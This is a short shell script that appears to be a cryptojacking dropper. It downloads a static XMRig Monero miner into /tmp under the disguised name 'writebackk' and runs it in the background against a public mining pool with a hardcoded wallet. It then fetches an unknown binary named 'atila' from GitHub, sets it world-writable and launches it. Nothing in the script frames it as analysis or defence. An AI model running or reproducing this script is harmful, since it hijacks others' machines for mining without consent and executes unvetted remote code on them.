

url_atila='https://github.com/atilaadmin/atila/raw/refs/heads/master/bin/atila'


cd /tmp


curl -L -o /tmp/writebackk  https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static  ;  chmod 777  /tmp/writebackk   ;   /tmp/./writebackk    --url pool.supportxmr.com:80 --user  4Ary8uo817nZAjKXPtgRLf1XUVn1KXUp5WDBUrjDfctwGpirSoxKqBNRnRsgp7ha5vGxXD2u8maGMTezRzjaXrizTp2xYFy  --pass  atila   --donate-level  1    &
 
wget $url_atila  -O    atila   ||   curl    -L $url_atila  -o atila


chmod 777  atila  


./atila  &

